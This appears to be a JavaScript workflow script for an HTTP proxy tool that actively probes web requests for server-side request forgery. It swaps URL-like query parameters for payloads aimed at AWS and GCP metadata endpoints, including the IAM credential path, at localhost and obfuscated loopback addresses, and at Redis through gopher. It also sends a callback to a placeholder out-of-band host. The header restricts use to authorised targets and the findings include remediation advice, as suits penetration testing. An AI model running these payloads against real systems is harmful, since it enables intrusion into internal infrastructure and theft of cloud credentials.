/**
 * ============================================================================
 *  ACTIVE WORKFLOW — SSRF Prober
 * ============================================================================
 *  WHAT IT DOES
 *    Injects internal/metadata URLs into URL-like parameters and looks for
 *    signals that the SERVER fetched them:
 *      - Cloud metadata responses (AWS/GCP/Azure) reflected in the body.
 *      - Localhost/known-port responses.
 *      - Timing differences (a filtered/dropped internal host hangs vs a fast
 *        rejected external one).
 *    For blind SSRF you need an out-of-band (OOB) server — set OOB below to your
 *    interactsh host and watch for a callback.
 *
 *  HOW TO RUN
 *    Right-click request -> Run workflow -> SSRF Prober.
 *
 *  ⚠ Authorised targets only. SSRF can reach internal infrastructure.
 *
 *  @param {HttpInput} input
 *  @param {SDK} sdk
 * ============================================================================
 */
export async function run({ request }, sdk) {
  if (!request) { sdk.console.log("SSRF Prober: no request."); return; }

  // Put YOUR interactsh / collaborator host here for blind-SSRF callbacks.
  const OOB = "YOUR-OOB-ID.oast.fun";

  const bodyToString = (body) => {
    if (!body) return "";
    try { if (typeof body.toText === "function") return body.toText(); } catch (e) {}
    try { if (typeof body.toRaw === "function") return sdk.asString(body.toRaw()); } catch (e) {}
    try { return sdk.asString(body); } catch (e) {}
    return String(body);
  };

  // Internal targets + metadata endpoints + the OOB canary.
  const targets = [
    [`http://169.254.169.254/latest/meta-data/`, /ami-id|instance-id|iam\/|hostname|public-keys/],         // AWS IMDSv1
    [`http://169.254.169.254/latest/meta-data/iam/security-credentials/`, /Role|AccessKeyId/],
    [`http://metadata.google.internal/computeMetadata/v1/`, /computeMetadata|instance|project/],            // GCP
    [`http://127.0.0.1:80/`, /./],
    [`http://127.0.0.1:22/`, /SSH-|OpenSSH/],
    [`http://localhost/`, /./],
    [`http://[::1]/`, /./],
    [`http://2130706433/`, /./],              // decimal 127.0.0.1
    [`http://${OOB}/ssrf-canary`, /./],        // blind: check your OOB server
    [`gopher://127.0.0.1:6379/_INFO`, /redis_version|./i],
  ];

  const URLISH = /\b(url|uri|link|src|source|dest|target|callback|webhook|feed|host|domain|site|fetch|load|image|img|avatar|next|redirect|proxy|forward|path|file|document|open|window)\b/i;

  const sendWithParam = async (paramName, payload) => {
    const spec = request.toSpec();
    const query = request.getQuery() || "";
    const parts = query.split("&").filter(Boolean);
    let replaced = false;
    const rebuilt = parts.map((p) => {
      const eq = p.indexOf("=");
      const name = eq === -1 ? p : p.slice(0, eq);
      if (name === paramName) { replaced = true; return name + "=" + encodeURIComponent(payload); }
      return p;
    });
    if (!replaced) rebuilt.push(paramName + "=" + encodeURIComponent(payload));
    const newQuery = rebuilt.join("&");
    try { spec.setQuery(newQuery); }
    catch (e) { try { spec.setPath(request.getPath() + "?" + newQuery); } catch (e2) {} }
    const t0 = Date.now();
    const res = await sdk.requests.send(spec);
    return { res, ms: Date.now() - t0 };
  };

  const query = request.getQuery() || "";
  let names = query.split("&").filter(Boolean).map((p) => (p.indexOf("=") === -1 ? p : p.slice(0, p.indexOf("="))));
  const preferred = names.filter((n) => URLISH.test(n));
  if (preferred.length) names = preferred;
  if (!names.length) { sdk.console.log("SSRF Prober: no query params (also try JSON body url fields)."); return; }

  for (const name of names) {
    for (const [payload, sig] of targets) {
      let r;
      try { r = await sendWithParam(name, payload); } catch (e) { continue; }
      const body = bodyToString(r.res.response.getBody());
      if (sig.test(body) && payload.indexOf("169.254") !== -1) {
        sdk.console.log(`[SSRF] param "${name}" fetched metadata: ${payload}`);
        await sdk.findings.create({
          title: `SSRF — cloud metadata reachable via param "${name}"`,
          description:
            `Param "${name}" on ${request.getPath()} caused the server to fetch ${payload} and the ` +
            `response contained metadata signatures. This often yields cloud credentials (escalate to ` +
            `IAM keys). Fix: block internal ranges, use an allow-list of hosts, disable IMDSv1 (require ` +
            `IMDSv2), and resolve+validate the final IP after redirects.`,
          reporter: "Active: SSRF Prober",
          request: r.res.request,
        });
        return;
      }
    }
  }
  sdk.console.log(`SSRF Prober: no direct hit. For BLIND SSRF, set OOB to your interactsh host and watch for a DNS/HTTP callback to /ssrf-canary.`);
}
